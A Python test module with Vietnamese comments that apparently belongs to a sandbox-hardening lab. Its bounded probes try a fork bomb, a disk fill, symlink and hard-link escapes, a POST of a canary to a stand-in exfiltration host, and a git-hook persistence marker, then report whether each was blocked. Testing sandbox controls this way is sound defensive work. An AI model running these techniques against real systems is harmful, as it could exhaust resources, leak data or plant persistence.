"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
REPO = os.environ.get("D24_REPO", os.getcwd())

# Lý do thật của từng kết quả (errno + thông điệp), để kiểm định "blocked" thật hay giả (Bài 3.4).
# run_probes.py in ra stderr, không làm thay đổi định dạng probes.json mà asr.py đọc.
REASONS: dict[str, str] = {}


def _why(name: str, e: BaseException) -> None:
    code = getattr(e, "errno", None)
    REASONS[name] = f"{type(e).__name__} errno={code} ({errno.errorcode.get(code, '-') if code else '-'}): {e}"


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        REASONS["fork_bomb"] = f"tạo đủ {n} process"
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:                                 # EAGAIN: Resource temporarily unavailable
        _why("fork_bomb", e)
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        REASONS["disk_fill"] = f"ghi đủ {mb} MB vào {path}"
        return "LEAKED"
    except OSError as e:
        _why("disk_fill", e)
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str, name: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        REASONS[name] = f"ghi xuyên {link} → {OUTSIDE}"
        return "LEAKED"
    except OSError as e:
        _why(name, e)
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"), "symlink_traversal")


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"), "hard_link")


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        REASONS["exfiltration"] = f"POST {EXFIL_URL} thành công"
        return "LEAKED"
    except OSError as e:
        _why("exfiltration", e)
        return "blocked"


def git_hook_probe() -> str:
    """Probe 6 · persistence: cài cắm vào .git/hooks để code chạy lại ở lần `git commit` sau của dev.

    An toàn khi lỡ chạy ngoài sandbox: tên file kết thúc bằng `.d24probe` nên git KHÔNG BAO GIỜ chạy nó
    (git chỉ chạy đúng tên hook như `pre-commit`); mở bằng mode "x" nên không ghi đè file có sẵn;
    nội dung chỉ là comment; file do probe tạo bị xóa ngay. Ghi đúng một file vài chục byte.

    Chỉ tính "blocked" khi lỗi là lỗi QUYỀN GHI (EPERM/EACCES/EROFS) — đúng loại lỗi mà lớp chặn ghi
    của srt (bind mount read-only) hoặc container (--read-only / mount :ro) tạo ra. Không thấy .git/hooks
    hay file đã tồn tại là lỗi môi trường, trả "error: ..." (asr.py tính là lọt, không phải blocked giả).
    """
    hooks = os.path.join(REPO, ".git", "hooks")
    if not os.path.isdir(hooks):
        REASONS["git_hook_persistence"] = f"không thấy {hooks}"
        return f"error: không thấy {hooks} (đặt D24_REPO tới gốc repo)"
    target = os.path.join(hooks, "pre-commit.d24probe")
    created = False
    try:
        with open(target, "x") as f:
            created = True
            f.write("#!/bin/sh\n# d24 probe marker: vô hại, git không chạy file này\n")
        REASONS["git_hook_persistence"] = f"đã ghi {target}"
        return "LEAKED"
    except OSError as e:
        _why("git_hook_persistence", e)
        if e.errno in (errno.EPERM, errno.EACCES, errno.EROFS):
            return "blocked"
        return f"error: {e}"
    finally:
        if created and os.path.exists(target):
            os.remove(target)
